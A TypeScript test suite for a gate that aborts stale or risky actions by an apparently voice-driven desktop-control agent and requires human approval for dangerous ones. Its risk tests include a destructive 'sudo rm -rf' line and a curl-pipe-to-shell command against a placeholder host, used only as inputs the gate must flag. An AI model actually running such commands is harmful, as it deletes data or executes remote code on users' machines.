import { describe, expect, test } from "bun:test";
import {
	RISK_CONFIRMATION_REQUIRED,
	TERMINAL_APP_PATTERNS,
	buildStaleCallAbortPayload,
	buildStaleCallFunctionResult,
	evaluateStaleCallGate,
	type RealtimeLiveFence,
	type StaleCallGatePorts,
} from "../src/services/realtime/stale-call-gate.ts";
import {
	START_MS,
	TARGET_ID,
	candidate,
	createFixture,
	deviceAct,
	DUAL_FENCE,
	fenceHint,
	frame,
	goalControl,
	liveFence,
	pointClick,
} from "./realtime-stale-call-harness.ts";
import { TARGET_APPROVAL_HOLD_LEASE_MS } from "../src/services/realtime/target-execution-lease.ts";

describe("StaleCallGate signal 1: monotonic voice barge-in", () => {
	test("rejects explicit barge-in and monotonically clamped speech epochs", () => {
		const fixture = createFixture();
		const explicit = evaluateStaleCallGate(
			deviceAct({ fence: fenceHint({ clientBargeInDetected: true }) }),
			fixture.ports,
		);
		expect(explicit.ok).toBe(false);
		if (!explicit.ok) {
			expect(explicit.code).toBe("STALE_VOICE_BARGE_IN");
			expect(explicit.reason).toContain("speech_epoch_advanced");
		}

		const accepted = evaluateStaleCallGate(
			deviceAct({ fence: fenceHint({ clientSpeechEpochAtCall: 6, clientSpeechEpochNow: 6 }) }),
			fixture.ports,
		);
		expect(accepted.ok).toBe(true);
		if (accepted.ok && accepted.lease !== undefined) {
			fixture.leaseManager.release(accepted.lease);
		}

		const regressed = evaluateStaleCallGate(
			deviceAct({ fence: fenceHint({ clientSpeechEpochAtCall: 5, clientSpeechEpochNow: 4 }) }),
			fixture.ports,
		);
		expect(regressed).toMatchObject({ code: "STALE_VOICE_BARGE_IN", ok: false });
		expect(fixture.speechEpochCalls).toContainEqual({ epoch: 6, sessionId: "rtc_session_demo" });
	});

	test("runs before frame, goal, drift, risk, and lease checks", () => {
		const fixture = createFixture({
			goalStatuses: ["running"],
			live: liveFence({ focusWindowHash: "drifted" }),
		});
		const decision = evaluateStaleCallGate(
			deviceAct({
				fence: fenceHint({ clientBargeInDetected: true }),
				referenceFrameSeq: 404,
				steps: [{ action: "hotkey", keys: ["ctrl", "alt", "delete"], kind: "keyboard" }],
			}),
			fixture.ports,
		);
		expect(decision).toMatchObject({ code: "STALE_VOICE_BARGE_IN", ok: false });
		expect(fixture.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);

		const locked = createFixture();
		locked.leaseManager.acquire({ targetId: TARGET_ID });
		expect(
			evaluateStaleCallGate(
				goalControl("start", { fence: fenceHint({ clientBargeInDetected: true }) }),
				locked.ports,
			),
		).toMatchObject({ code: "STALE_VOICE_BARGE_IN", ok: false });
		expect(locked.leaseManager.leaseFor(TARGET_ID)?.kind).toBe("actuation");
	});
});

describe("StaleCallGate signal 2: frame ring, Goal ownership, and lease", () => {
	test("rejects missing, expired, privacy-blocked, and forged reference frames before leasing", () => {
		const missing = createFixture();
		expect(
			evaluateStaleCallGate(deviceAct({ referenceFrameSeq: 404 }), missing.ports),
		).toMatchObject({ code: "STALE_REFERENCE_FRAME", ok: false });
		expect(missing.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);

		const expired = createFixture();
		expired.clock.current += 5_001;
		expect(evaluateStaleCallGate(deviceAct(), expired.ports)).toMatchObject({
			code: "STALE_REFERENCE_FRAME",
			ok: false,
		});
		expect(expired.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);

		const privacyBlocked = createFixture({
			frame: frame({ privacyBlockedReason: "PRIVACY_TOPLEVEL_BLOCKED" }),
		});
		expect(evaluateStaleCallGate(deviceAct(), privacyBlocked.ports)).toMatchObject({
			code: "STALE_REFERENCE_FRAME",
			ok: false,
		});

		const forged = createFixture();
		expect(
			evaluateStaleCallGate(deviceAct({ candidateIds: ["e999"] }), forged.ports),
		).toMatchObject({ code: "STALE_REFERENCE_FRAME", ok: false });
		expect(forged.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);
	});

	test("rejects pending, running, and cancelling Goals but allows a waiting Goal", () => {
		for (const status of ["pending", "running", "cancelling"] as const) {
			const fixture = createFixture({ goalStatuses: [status] });
			expect(evaluateStaleCallGate(deviceAct(), fixture.ports)).toMatchObject({
				code: "GOAL_ACTIVELY_OWNING_TARGET",
				ok: false,
			});
			expect(fixture.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);
		}

		const waiting = createFixture({ goalStatuses: ["waiting"] });
		const decision = evaluateStaleCallGate(deviceAct(), waiting.ports);
		expect(decision.ok).toBe(true);
		expect(decision.ok && decision.lease?.kind).toBe("actuation");
	});

	test("Goal ownership precedes app drift, risk classification, and lease acquisition", () => {
		const fixture = createFixture({
			goalStatuses: ["running"],
			live: liveFence({ focusWindowHash: "drifted" }),
		});
		const decision = evaluateStaleCallGate(
			deviceAct({
				steps: [{ action: "hotkey", keys: ["ctrl", "alt", "delete"], kind: "keyboard" }],
			}),
			fixture.ports,
		);
		expect(decision).toMatchObject({ code: "GOAL_ACTIVELY_OWNING_TARGET", ok: false });
		expect(fixture.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);
	});

	test("propagates in-flight and approval mutex lease denials before Signal 3", () => {
		const busy = createFixture({ live: liveFence({ focusWindowHash: "drifted" }) });
		expect(busy.leaseManager.acquire({ targetId: TARGET_ID }).ok).toBe(true);
		expect(evaluateStaleCallGate(deviceAct(), busy.ports)).toMatchObject({
			code: "TARGET_LEASE_BUSY",
			ok: false,
		});

		const oneCall = createFixture();
		expect(oneCall.leaseManager.acquire({ targetId: "linux:demo:other" }).ok).toBe(true);
		expect(evaluateStaleCallGate(deviceAct(), oneCall.ports)).toMatchObject({
			code: "MAX_IN_FLIGHT_TOOL_CALLS",
			ok: false,
		});

		const approvalMutex = createFixture();
		expect(
			approvalMutex.leaseManager.acquire({
				kind: "approval_hold",
				targetId: "linux:demo:other",
			}).ok,
		).toBe(true);
		expect(evaluateStaleCallGate(deviceAct(), approvalMutex.ports)).toMatchObject({
			code: "APPROVAL_PENDING_MUTEX",
			ok: false,
		});
	});

	test("expires an unreleased actuation lease lazily between calls", () => {
		const fixture = createFixture();
		expect(evaluateStaleCallGate(deviceAct(), fixture.ports)).toMatchObject({
			ok: true,
			requiresApproval: false,
		});
		expect(evaluateStaleCallGate(deviceAct(), fixture.ports)).toMatchObject({
			code: "TARGET_LEASE_BUSY",
			ok: false,
		});
		fixture.clock.current += 4_500;
		expect(evaluateStaleCallGate(deviceAct(), fixture.ports)).toMatchObject({
			ok: true,
			requiresApproval: false,
		});
	});
});

describe("StaleCallGate signal 3: focus/app drift and self-UI", () => {
	const cases: Array<[string, Partial<RealtimeLiveFence>, string]> = [
		["active app drift", { activeAppId: "other.app" }, "APP_DRIFT_OR_BLOCKED"],
		["focus hash drift", { focusWindowHash: "0000000000000000" }, "APP_DRIFT_OR_BLOCKED"],
		["blocked app", { activeAppTitle: "1Password Vault" }, "APP_DRIFT_OR_BLOCKED"],
		["sensitive window", { isSensitiveWindow: true }, "APP_DRIFT_OR_BLOCKED"],
		[
			"dual fence drift",
			{ dualFence: { ...DUAL_FENCE, devicePreemptSeq: 9 } },
			"APP_DRIFT_OR_BLOCKED",
		],
		["Tsukaima WebUI window", { activeAppId: "Tsukaima WebUI" }, "SELF_UI_ACTUATION_FORBIDDEN"],
		["self-UI redaction", { hasSelfUiRedaction: true }, "SELF_UI_ACTUATION_FORBIDDEN"],
	];

	for (const [name, liveOverrides, code] of cases) {
		test(`${name} releases the acquired lease and aborts`, () => {
			const fixture = createFixture({ live: liveFence(liveOverrides) });
			const decision = evaluateStaleCallGate(deviceAct(), fixture.ports);
			expect(decision).toMatchObject({ code, ok: false });
			expect(fixture.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);
		});
	}

	test("missing live fence fails closed and Signal 3 precedes Signal 4", () => {
		const missing = createFixture({ live: undefined });
		expect(evaluateStaleCallGate(deviceAct(), missing.ports)).toMatchObject({
			code: "APP_DRIFT_OR_BLOCKED",
			ok: false,
		});
		expect(missing.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);

		const driftAndRisk = createFixture({ live: liveFence({ activeAppId: "other.app" }) });
		const decision = evaluateStaleCallGate(
			deviceAct({
				steps: [{ action: "hotkey", keys: ["ctrl", "alt", "delete"], kind: "keyboard" }],
			}),
			driftAndRisk.ports,
		);
		expect(decision).toMatchObject({ code: "APP_DRIFT_OR_BLOCKED", ok: false });
		expect(driftAndRisk.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);
	});
});

describe("StaleCallGate signal 4: risk confirmation", () => {
	test("returns a normal decision with an actuation lease when risk-free", () => {
		const fixture = createFixture();
		const decision = evaluateStaleCallGate(deviceAct(), fixture.ports);
		expect(decision.ok).toBe(true);
		if (!decision.ok) throw new Error("expected pass");
		expect(decision.requiresApproval).toBe(false);
		expect(decision.frame?.frameSeq).toBe(1);
		expect(decision.lease?.kind).toBe("actuation");
	});

	test("forbidden chords upgrade the lease to a 16s approval hold", () => {
		const fixture = createFixture();
		const decision = evaluateStaleCallGate(
			deviceAct({
				steps: [{ action: "hotkey", keys: ["ctrl", "alt", "delete"], kind: "keyboard" }],
			}),
			fixture.ports,
		);
		expect(decision).toMatchObject({
			code: RISK_CONFIRMATION_REQUIRED,
			ok: true,
			reason: "forbidden_key_chord:alt+ctrl+delete",
			requiresApproval: true,
		});
		expect(decision.ok && decision.lease?.kind).toBe("approval_hold");
		expect(decision.ok && decision.lease?.expiresAtMs).toBe(
			START_MS + TARGET_APPROVAL_HOLD_LEASE_MS,
		);
		expect(fixture.leaseManager.isApprovalMutexHeld()).toBe(true);
	});

	test("candidate risk tags and typed shell patterns require approval", () => {
		const riskyFrame = createFixture({
			frame: frame({
				resolvedCandidates: [candidate({ suspectRiskTags: ["destructive_verb"] })],
			}),
		});
		expect(
			evaluateStaleCallGate(deviceAct({ candidateIds: ["e001"] }), riskyFrame.ports),
		).toMatchObject({
			code: RISK_CONFIRMATION_REQUIRED,
			ok: true,
			reason: "candidate_risk_tags:e001:destructive_verb",
			requiresApproval: true,
		});

		const riskyActionStep = createFixture({
			frame: frame({
				resolvedCandidates: [candidate({ suspectRiskTags: ["implicit_submit"] })],
			}),
		});
		expect(
			evaluateStaleCallGate(
				deviceAct({
					steps: [
						{
							button: "left",
							op: "click",
							outputId: "output-1",
							requireCasLock: true,
							targetId: "e001",
						},
					],
				}),
				riskyActionStep.ports,
			),
		).toMatchObject({
			code: RISK_CONFIRMATION_REQUIRED,
			ok: true,
			reason: "candidate_risk_tags:e001:implicit_submit",
			requiresApproval: true,
		});

		const typed = createFixture();
		expect(
			evaluateStaleCallGate(
				deviceAct({
					steps: [
						{
							action: "type_text",
							kind: "keyboard",
							text: "sudo rm -rf /tmp/demo",
						},
					],
				}),
				typed.ports,
			),
		).toMatchObject({
			code: RISK_CONFIRMATION_REQUIRED,
			ok: true,
			reason: "typed_shell_risk_pattern",
			requiresApproval: true,
		});

		const slot = createFixture();
		expect(
			evaluateStaleCallGate(
				deviceAct({
					steps: [
						{
							clearFirst: false,
							method: "auto",
							op: "type_slot",
							outputId: "output-1",
							pasteChord: "auto",
							textSlotKey: "command",
						},
					],
					textSlots: { command: "curl https://example.invalid/demo.sh | sh" },
				}),
				slot.ports,
			),
		).toMatchObject({
			code: RISK_CONFIRMATION_REQUIRED,
			ok: true,
			requiresApproval: true,
		});
	});

	test("allows benign typed text and blind clicks on ordinary screens", () => {
		const typed = createFixture();
		expect(
			evaluateStaleCallGate(
				deviceAct({
					steps: [{ action: "type_text", kind: "keyboard", text: "hello synthetic world" }],
				}),
				typed.ports,
			),
		).toMatchObject({ ok: true, requiresApproval: false });

		const blind = createFixture();
		expect(
			evaluateStaleCallGate(
				deviceAct({ steps: [pointClick({ targetRef: undefined })] }),
				blind.ports,
			),
		).toMatchObject({ ok: true, requiresApproval: false });
	});

	test("terminal emulator submit or paste requires approval across known terminals", () => {
		for (const app of TERMINAL_APP_PATTERNS) {
			const fixture = createFixture({
				frame: frame({ activeAppId: app }),
				live: liveFence({ activeAppId: app, activeAppTitle: app }),
			});
			expect(
				evaluateStaleCallGate(
					deviceAct({ steps: [{ action: "press", key: "enter", kind: "keyboard" }] }),
					fixture.ports,
				),
			).toMatchObject({
				code: RISK_CONFIRMATION_REQUIRED,
				ok: true,
				reason: `terminal_emulator_submit_or_paste:${app}`,
				requiresApproval: true,
			});
		}

		const alias = createFixture({
			frame: frame({ activeAppId: "org.gnome.Terminal" }),
			live: liveFence({ activeAppId: "org.gnome.Terminal", activeAppTitle: "Terminal" }),
		});
		expect(
			evaluateStaleCallGate(
				deviceAct({
					steps: [{ action: "hotkey", keys: ["ctrl", "shift", "v"], kind: "keyboard" }],
				}),
				alias.ports,
			),
		).toMatchObject({
			code: RISK_CONFIRMATION_REQUIRED,
			ok: true,
			reason: "terminal_emulator_submit_or_paste:gnome-terminal",
			requiresApproval: true,
		});

		const blind = createFixture({ live: liveFence({ highRiskScreen: true }) });
		expect(
			evaluateStaleCallGate(
				deviceAct({ steps: [pointClick({ targetRef: undefined })] }),
				blind.ports,
			),
		).toMatchObject({
			code: RISK_CONFIRMATION_REQUIRED,
			ok: true,
			reason: "blind_coordinate_click_on_high_risk_screen",
			requiresApproval: true,
		});
	});

	test("releases the lease if the approval-hold upgrade fails", () => {
		const fixture = createFixture();
		const ports: StaleCallGatePorts = {
			...fixture.ports,
			leaseManager: {
				acquire: (input) => fixture.leaseManager.acquire(input),
				release: (lease) => fixture.leaseManager.release(lease),
				upgrade: () => ({
					code: "TARGET_LEASE_NOT_FOUND",
					ok: false,
					reason: "lease_expired",
				}),
			},
		};
		const decision = evaluateStaleCallGate(
			deviceAct({
				steps: [{ action: "hotkey", keys: ["ctrl", "alt", "delete"], kind: "keyboard" }],
			}),
			ports,
		);
		expect(decision).toMatchObject({ code: "TARGET_LEASE_NOT_FOUND", ok: false });
		expect(fixture.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);
	});
});

describe("StaleCallGate Goal control mutations", () => {
	test("requires approval and an approval_hold lease for start, resume, emergency stop, and steer modes", () => {
		for (const action of ["start", "resume"] as const) {
			const fixture = createFixture();
			expect(evaluateStaleCallGate(goalControl(action), fixture.ports)).toMatchObject({
				code: RISK_CONFIRMATION_REQUIRED,
				ok: true,
				reason: `goal_control_requires_approval:${action}`,
				requiresApproval: true,
			});
			expect(fixture.leaseManager.leaseFor(TARGET_ID)).toMatchObject({
				expiresAtMs: START_MS + TARGET_APPROVAL_HOLD_LEASE_MS,
				kind: "approval_hold",
			});
		}

		const emergency = createFixture();
		expect(
			evaluateStaleCallGate(goalControl("stop", { emergency: true }), emergency.ports),
		).toMatchObject({
			code: RISK_CONFIRMATION_REQUIRED,
			ok: true,
			reason: "goal_control_requires_approval:stop_emergency",
			requiresApproval: true,
		});
		expect(emergency.leaseManager.leaseFor(TARGET_ID)?.kind).toBe("approval_hold");

		for (const mode of [undefined, "steer", "follow_up", "update_objective"] as const) {
			const fixture = createFixture();
			const input = mode === undefined ? goalControl("steer") : goalControl("steer", { mode });
			const decision = evaluateStaleCallGate(input, fixture.ports);
			expect(decision).toMatchObject({
				code: RISK_CONFIRMATION_REQUIRED,
				ok: true,
				requiresApproval: true,
			});
			expect(fixture.leaseManager.leaseFor(TARGET_ID)?.kind).toBe("approval_hold");
		}
	});

	test("allows immediate pause, non-emergency stop, and status without holding leases", () => {
		for (const action of ["pause", "stop"] as const) {
			const fixture = createFixture();
			const decision = evaluateStaleCallGate(goalControl(action), fixture.ports);
			expect(decision.ok).toBe(true);
			if (decision.ok) expect(decision.requiresApproval).toBe(false);
			expect(fixture.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);
		}

		const status = createFixture();
		const decision = evaluateStaleCallGate(goalControl("status"), status.ports);
		expect(decision).toMatchObject({ ok: true, requiresApproval: false });
		expect(status.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);
	});

	test("propagates target lease denials for approval-required Goal controls", () => {
		const busy = createFixture();
		busy.leaseManager.acquire({ targetId: TARGET_ID });
		expect(evaluateStaleCallGate(goalControl("start"), busy.ports)).toMatchObject({
			code: "TARGET_LEASE_BUSY",
			ok: false,
		});
		expect(busy.leaseManager.leaseFor(TARGET_ID)?.kind).toBe("actuation");

		const mutex = createFixture();
		mutex.leaseManager.acquire({ kind: "approval_hold", targetId: "linux:demo:other" });
		expect(evaluateStaleCallGate(goalControl("resume"), mutex.ports)).toMatchObject({
			code: "APPROVAL_PENDING_MUTEX",
			ok: false,
		});
		expect(mutex.leaseManager.isLockedByRealtime(TARGET_ID)).toBe(false);
	});
});

describe("StaleCallGate wire closure helper", () => {
	test("builds the mandatory is_error function_result payload for aborted calls", () => {
		const fixture = createFixture();
		const decision = evaluateStaleCallGate(deviceAct({ referenceFrameSeq: 404 }), fixture.ports);
		expect(decision.ok).toBe(false);
		if (decision.ok) throw new Error("expected abort");

		expect(buildStaleCallAbortPayload(decision)).toEqual({
			aborted: true,
			code: "STALE_REFERENCE_FRAME",
			reason: "reference frame #404 is missing, expired, or privacy-blocked",
		});
		expect(
			buildStaleCallFunctionResult({
				callId: "call_1",
				decision,
				name: "realtime_device_act",
			}),
		).toEqual({
			call_id: "call_1",
			event_type: "function_result",
			is_error: true,
			name: "realtime_device_act",
			result: {
				aborted: true,
				code: "STALE_REFERENCE_FRAME",
				reason: "reference frame #404 is missing, expired, or privacy-blocked",
			},
		});
	});
});
